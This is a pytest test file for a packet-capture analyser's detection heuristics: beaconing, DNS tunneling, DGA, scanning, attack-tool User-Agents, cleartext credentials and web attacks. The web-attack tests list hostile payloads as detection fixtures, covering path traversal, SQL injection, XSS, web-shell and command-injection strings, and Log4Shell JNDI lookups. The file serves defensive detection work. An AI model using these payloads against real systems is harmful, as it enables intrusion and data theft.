from __future__ import annotations

import pytest

from wirescope.detection.heuristics import _web_attack_category, run_heuristics
from wirescope.models import (
    AnalysisResult,
    ArpEntry,
    CaptureInfo,
    Conversation,
    DnsRecord,
    HttpTransaction,
    PortStats,
)


def _empty_result() -> AnalysisResult:
    return AnalysisResult(
        capture=CaptureInfo(file_name="x", file_size_bytes=0, capture_start=0.0, capture_end=1.0)
    )


def test_plaintext_http_finding():
    result = _empty_result()
    result.http_transactions.append(
        HttpTransaction(direction="request", src_ip="a", dst_ip="b", timestamp=1.0, method="GET")
    )
    findings = run_heuristics(result)
    assert any("Plaintext HTTP" in f.title for f in findings)


def test_plaintext_telnet_finding_from_port_stats():
    result = _empty_result()
    result.ports_dst[(23, "TCP")] = PortStats(port=23, protocol="TCP", packet_count=5, service_name="Telnet")
    findings = run_heuristics(result)
    telnet = [f for f in findings if "Telnet" in f.title]
    assert len(telnet) == 1
    assert telnet[0].severity.value == "MEDIUM"


def test_many_destination_ports_triggers_scanning_finding():
    result = _empty_result()
    for port in range(2000, 2020):  # 20 distinct ports >= threshold (15)
        key = ("scanner", None, "victim", port, "TCP")
        result.conversations[key] = Conversation(
            src_ip="scanner", src_port=None, dst_ip="victim", dst_port=port, protocol="TCP"
        )
    findings = run_heuristics(result)
    assert any("many distinct destination ports" in f.title for f in findings)


def test_many_peers_triggers_finding():
    result = _empty_result()
    for i in range(25):
        key = ("host", None, f"peer{i}", None, "TCP")
        result.conversations[key] = Conversation(
            src_ip="host", src_port=None, dst_ip=f"peer{i}", dst_port=None, protocol="TCP"
        )
    findings = run_heuristics(result)
    assert any("many unique peers" in f.title for f in findings)


def test_arp_inconsistency_finding():
    result = _empty_result()
    entry = ArpEntry(ip="10.0.0.1")
    entry.mac_addresses.update({"aa:aa:aa:aa:aa:aa", "bb:bb:bb:bb:bb:bb"})
    result.arp_entries["10.0.0.1"] = entry
    findings = run_heuristics(result)
    assert any("ARP inconsistency" in f.title for f in findings)


def test_no_arp_finding_when_single_mac():
    result = _empty_result()
    entry = ArpEntry(ip="10.0.0.1")
    entry.mac_addresses.add("aa:aa:aa:aa:aa:aa")
    result.arp_entries["10.0.0.1"] = entry
    findings = run_heuristics(result)
    assert not any("ARP inconsistency" in f.title for f in findings)


def test_long_dns_label_finding():
    result = _empty_result()
    long_label = "a" * 60
    result.dns_records.append(
        DnsRecord(query_name=f"{long_label}.example.com", query_type="A", source="a", destination="b", timestamp=1.0)
    )
    findings = run_heuristics(result)
    assert any("long DNS label" in f.title for f in findings)


def test_dns_burst_finding():
    result = _empty_result()
    for i in range(150):
        result.dns_records.append(
            DnsRecord(query_name=f"q{i}.example.com", query_type="A", source="10.0.0.5", destination="b", timestamp=float(i))
        )
    findings = run_heuristics(result)
    assert any("DNS query burst" in f.title for f in findings)


def test_large_transfer_finding():
    result = _empty_result()
    result.conversations[("a", 1, "b", 2, "TCP")] = Conversation(
        src_ip="a", src_port=1, dst_ip="b", dst_port=2, protocol="TCP", byte_count=100 * 1024 * 1024
    )
    findings = run_heuristics(result)
    assert any("Large data transfer" in f.title for f in findings)


def test_no_findings_on_boring_capture():
    result = _empty_result()
    findings = run_heuristics(result)
    assert findings == []


def test_findings_are_sorted_by_severity():
    result = _empty_result()
    entry = ArpEntry(ip="10.0.0.1")  # MEDIUM
    entry.mac_addresses.update({"aa", "bb"})
    result.arp_entries["10.0.0.1"] = entry
    result.dns_records.append(  # generates an INFO (NXDOMAIN) - not present here, skip
        DnsRecord(query_name="x.com", query_type="A", source="a", destination="b", timestamp=1.0)
    )
    result.conversations[("a", 1, "b", 2, "TCP")] = Conversation(  # INFO
        src_ip="a", src_port=1, dst_ip="b", dst_port=2, protocol="TCP", byte_count=100 * 1024 * 1024
    )
    findings = run_heuristics(result)
    severities = [f.severity.value for f in findings]
    order = {"HIGH": 0, "MEDIUM": 1, "LOW": 2, "INFO": 3}
    assert severities == sorted(severities, key=lambda s: order[s])


# --- Beaconing ----------------------------------------------------------

def _beacon_result(times: list[float]) -> AnalysisResult:
    result = _empty_result()
    result.connection_starts[("10.0.0.5", "203.0.113.10", 8080)] = times
    return result


def test_regular_connections_raise_beaconing_finding():
    result = _beacon_result([1000.0 + 30 * i + (0.4 if i % 2 else -0.3) for i in range(12)])
    findings = [f for f in run_heuristics(result) if "beaconing" in f.title]
    assert len(findings) == 1
    f = findings[0]
    assert f.severity.value == "MEDIUM"
    assert f.host == "10.0.0.5"
    assert "203.0.113.10:8080" in f.evidence and "every ~30." in f.evidence
    assert f.confidence == "medium"


def test_irregular_connections_do_not_raise_beaconing():
    times = [0, 4, 31, 33, 120, 125, 300, 302, 500, 760]
    assert not [f for f in run_heuristics(_beacon_result(times)) if "beaconing" in f.title]


def test_too_few_connections_do_not_raise_beaconing():
    assert not [f for f in run_heuristics(_beacon_result([0, 60, 120, 180])) if "beaconing" in f.title]


def test_fast_retries_are_not_beaconing():
    # SYN retransmissions every 0.5s are not a beacon
    times = [i * 0.5 for i in range(20)]
    assert not [f for f in run_heuristics(_beacon_result(times)) if "beaconing" in f.title]


# --- DNS tunneling ------------------------------------------------------

def _dns_query(name: str, qtype: str = "A") -> DnsRecord:
    return DnsRecord(query_name=name, query_type=qtype, source="10.0.0.5", destination="10.0.0.1", timestamp=1.0)


def test_random_subdomains_raise_dns_tunneling_finding():
    import hashlib

    result = _empty_result()
    for i in range(40):
        chunk = hashlib.sha256(str(i).encode()).hexdigest()[:40]
        result.dns_records.append(_dns_query(f"{chunk}.exfil.example", "TXT"))
    findings = [f for f in run_heuristics(result) if f.title == "Possible DNS tunneling"]
    assert len(findings) == 1
    assert "exfil.example" in findings[0].evidence
    assert "40 unique subdomains" in findings[0].evidence
    assert "TXT/NULL" in findings[0].evidence


def test_normal_subdomains_do_not_raise_dns_tunneling():
    result = _empty_result()
    for name in ["www", "mail", "api", "cdn", "static", "img", "login", "docs"] * 5:
        result.dns_records.append(_dns_query(f"{name}.example.com"))
    assert not [f for f in run_heuristics(result) if f.title == "Possible DNS tunneling"]


def test_few_long_subdomains_are_not_enough_for_tunneling():
    result = _empty_result()
    for i in range(5):
        result.dns_records.append(_dns_query(f"{'a1b2c3d4e5' * 4}{i}.x.example"))
    assert not [f for f in run_heuristics(result) if f.title == "Possible DNS tunneling"]


# --- DGA ----------------------------------------------------------------

def _nx(name: str, client: str = "10.0.0.9") -> DnsRecord:
    return DnsRecord(query_name=name, query_type="A", source="10.0.0.1", destination=client,
                     timestamp=1.0, is_response=True, response_code="NXDOMAIN")


def test_many_random_nxdomains_raise_dga_finding():
    import hashlib

    result = _empty_result()
    for i in range(20):
        label = hashlib.md5(str(i).encode()).hexdigest()[:14]
        result.dns_records.append(_nx(f"{label}.com"))
    f = [x for x in run_heuristics(result) if "DGA" in x.title]
    assert len(f) == 1 and f[0].severity.value == "MEDIUM" and f[0].host == "10.0.0.9"


def test_few_nxdomains_do_not_raise_dga():
    result = _empty_result()
    for i in range(5):
        result.dns_records.append(_nx(f"typo{i}.example.com"))
    assert not [x for x in run_heuristics(result) if "DGA" in x.title]


# --- User-Agent -----------------------------------------------------------

def _req(ua: str, src: str = "10.0.0.66") -> HttpTransaction:
    return HttpTransaction(direction="request", src_ip=src, dst_ip="10.0.0.80", timestamp=1.0,
                           method="GET", path="/", user_agent=ua)


def test_attack_tool_user_agent_is_flagged_medium():
    result = _empty_result()
    result.http_transactions += [_req("sqlmap/1.8.2#stable (https://sqlmap.org)")] * 3
    f = [x for x in run_heuristics(result) if "attack tool" in x.title]
    assert len(f) == 1
    assert f[0].severity.value == "MEDIUM" and "sqlmap" in f[0].title and "3 request" in f[0].evidence


def test_scripted_client_user_agent_is_info():
    result = _empty_result()
    result.http_transactions.append(_req("python-requests/2.31.0"))
    result.http_transactions.append(_req("Mozilla/5.0 (Windows NT; Windows NT 10.0) WindowsPowerShell/5.1", src="10.0.0.7"))
    f = [x for x in run_heuristics(result) if "Scripted" in x.title]
    assert {x.title for x in f} == {
        "Scripted HTTP client User-Agent (python-requests)",
        "Scripted HTTP client User-Agent (PowerShell)",
    }
    assert all(x.severity.value == "INFO" for x in f)


def test_browser_user_agent_is_not_flagged():
    result = _empty_result()
    result.http_transactions.append(_req("Mozilla/5.0 (X11; Linux x86_64) Firefox/126.0"))
    assert not [x for x in run_heuristics(result) if "User-Agent" in x.title]


# --- web attack patterns ----------------------------------------------------


@pytest.mark.parametrize(
    ("text", "category"),
    [
        ("/download.php?file=../../../../etc/passwd", "path traversal"),
        ("/static/..\\..\\windows\\win.ini", "path traversal"),
        ("/product.php?id=1 UNION SELECT username,password FROM users", "SQL injection"),
        ("/product.php?id=1 UNION/**/ALL/**/SELECT 1", "SQL injection"),
        ("/item?id=1' OR '1'='1", "SQL injection"),
        ("/item?id=1 AND SLEEP(5)", "SQL injection"),
        ("/q?x=<script>alert(1)</script>", "cross-site scripting"),
        ("/q?x=<img src=x onerror=alert(1)>", "cross-site scripting"),
        ("/uploads/shell.php?cmd=id", "command injection / web shell"),
        ("/ping?host=127.0.0.1;cat /etc/hostname", "command injection / web shell"),
        ("${jndi:ldap://10.0.0.1:1389/a}", "Log4Shell / JNDI lookup"),
        ("${${lower:j}ndi:ldap://x/a}", "Log4Shell / JNDI lookup"),
    ],
)
def test_web_attack_patterns_detected(text, category):
    assert _web_attack_category(text) == category


@pytest.mark.parametrize(
    "text",
    [
        "/",
        "/search?q=union+station+opening+hours",
        "/blog/2026/12/select-the-best-laptop",
        "/products?id=12&sort=price",
        "/app;jsessionid=ABC123",
        "/item;id=5",
        "/docs/scripting-guide",
        "/catalog/cats-and-dogs",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    ],
)
def test_web_attack_patterns_ignore_normal_requests(text):
    assert _web_attack_category(text) is None


def test_web_attack_findings_decode_and_group(tmp_path):
    from wirescope.detection.heuristics import _web_attack_findings
    from wirescope.models import AnalysisResult, CaptureInfo, HttpTransaction

    result = AnalysisResult(capture=CaptureInfo(file_name="t", file_size_bytes=0, capture_start=None, capture_end=None))
    for i in range(3):
        result.http_transactions.append(
            HttpTransaction(direction="request", src_ip="10.0.0.66", dst_ip="10.0.0.80", timestamp=float(i), method="GET", path=f"/f?p=%252e%252e%252fetc%252fpasswd{i}")
        )
    result.http_transactions.append(
        HttpTransaction(direction="request", src_ip="10.0.0.66", dst_ip="10.0.0.80", timestamp=9.0, method="GET", path="/", user_agent="${jndi:ldap://x/a}")
    )
    findings = _web_attack_findings(result)
    titles = sorted(f.title for f in findings)
    assert titles == [
        "Web attack pattern in HTTP request (Log4Shell / JNDI lookup)",
        "Web attack pattern in HTTP request (path traversal)",
    ]
    traversal = next(f for f in findings if "traversal" in f.title)
    assert "3 request(s)" in traversal.evidence and traversal.host == "10.0.0.66"
    jndi = next(f for f in findings if "JNDI" in f.title)
    assert "User-Agent ${jndi" in jndi.evidence


def test_uncommon_port_ignores_client_ephemeral_port(tmp_path):
    """A long session to :4444 - the server's replies all go to the client's
    ephemeral port, which must not be reported as a second 'uncommon port'."""
    from scapy.layers.inet import IP, TCP
    from scapy.layers.l2 import Ether
    from scapy.packet import Raw
    from scapy.utils import wrpcap

    from wirescope.analyzer import Analyzer
    from wirescope.detection.heuristics import run_heuristics

    pkts = []
    for i in range(80):
        a = Ether() / IP(src="10.0.0.80", dst="10.0.0.66") / TCP(sport=51515, dport=4444, flags="PA") / Raw(b"out\n")
        b = Ether() / IP(src="10.0.0.66", dst="10.0.0.80") / TCP(sport=4444, dport=51515, flags="PA") / Raw(b"in\n")
        a.time, b.time = 100 + i, 100 + i + 0.1
        pkts += [a, b]
    path = tmp_path / "rs.pcap"
    wrpcap(str(path), pkts)
    findings = [f for f in run_heuristics(Analyzer(path).run()) if f.title == "Traffic to an uncommon port"]
    assert [f.evidence.split(":")[0] for f in findings] == ["Port 4444/TCP"]


# --- credentials, downloads, ATT&CK, triage ---------------------------------


def test_credential_finding_grouped_and_mapped_to_attack():
    from wirescope.models import CredentialRecord

    r = _empty_result()
    for user in ["admin", "admin", "root"]:
        r.credentials.append(
            CredentialRecord(protocol="FTP", kind="USER/PASS", src_ip="10.0.0.5", src_port=40000, dst_ip="10.0.0.21",
                             dst_port=21, timestamp=1.0, username=user, secret="W********!", secret_length=10)
        )
    [f] = [f for f in run_heuristics(r) if f.title.startswith("Cleartext credentials")]
    assert f.title == "Cleartext credentials observed (FTP)"
    assert f.severity.value == "HIGH" and f.host == "10.0.0.5"
    assert "3 login(s)" in f.evidence and "'admin', 'root'" in f.evidence and "masked" in f.evidence
    assert f.mitre_attack == ["T1552", "T1040"]


def test_executable_download_finding():
    r = _empty_result()
    r.http_transactions += [
        HttpTransaction(direction="request", src_ip="10.0.0.5", dst_ip="203.0.113.9", timestamp=1.0, method="GET",
                        host="203.0.113.9", path="/payload.EXE?x=1"),
        HttpTransaction(direction="response", src_ip="198.51.100.4", dst_ip="10.0.0.6", timestamp=2.0,
                        status_code=200, content_type="application/x-msdownload; charset=binary"),
        HttpTransaction(direction="request", src_ip="10.0.0.7", dst_ip="198.51.100.4", timestamp=3.0, method="GET",
                        host="news", path="/exercise-tips.html"),
    ]
    fs = [f for f in run_heuristics(r) if f.title == "Executable or script downloaded over HTTP"]
    assert sorted(f.host for f in fs) == ["10.0.0.5", "10.0.0.6"]
    assert all(f.mitre_attack == ["T1105"] for f in fs)


def test_attack_mapping_and_triage_ranking():
    from wirescope.detection.attack import describe, techniques_for, url
    from wirescope.detection.triage import rank_hosts
    from wirescope.models import Finding, Severity

    assert techniques_for("Host contacted many distinct destination ports") == ["T1046"]
    assert techniques_for("Security scanner / attack tool User-Agent (gobuster)") == ["T1595.003"]
    assert techniques_for("Security scanner / attack tool User-Agent (sqlmap)") == ["T1595.002"]
    assert techniques_for("IOC match: known IP address observed") == []
    assert describe("T1046") == "T1046 Network Service Discovery"
    assert url("T1071.004") == "https://attack.mitre.org/techniques/T1071/004/"

    def f(sev, host, title="x", ids=()):
        return Finding(title=title, severity=sev, description="", evidence="", confidence="low", host=host, mitre_attack=list(ids))

    ranked = rank_hosts([
        f(Severity.MEDIUM, "10.0.0.2", "a", ["T1046"]),
        f(Severity.MEDIUM, "10.0.0.2", "b", ["T1046", "T1071"]),
        f(Severity.HIGH, "10.0.0.1"),
        f(Severity.INFO, "10.0.0.3"),
        f(Severity.LOW, None),
    ])
    assert [(h.ip, h.score, h.top_severity.value) for h in ranked] == [
        ("10.0.0.1", 10.0, "HIGH"), ("10.0.0.2", 10.0, "MEDIUM"), ("10.0.0.3", 0.5, "INFO"),
    ]
    assert ranked[1].mitre_attack == ["T1046", "T1071"] and ranked[1].titles == ["a", "b"]
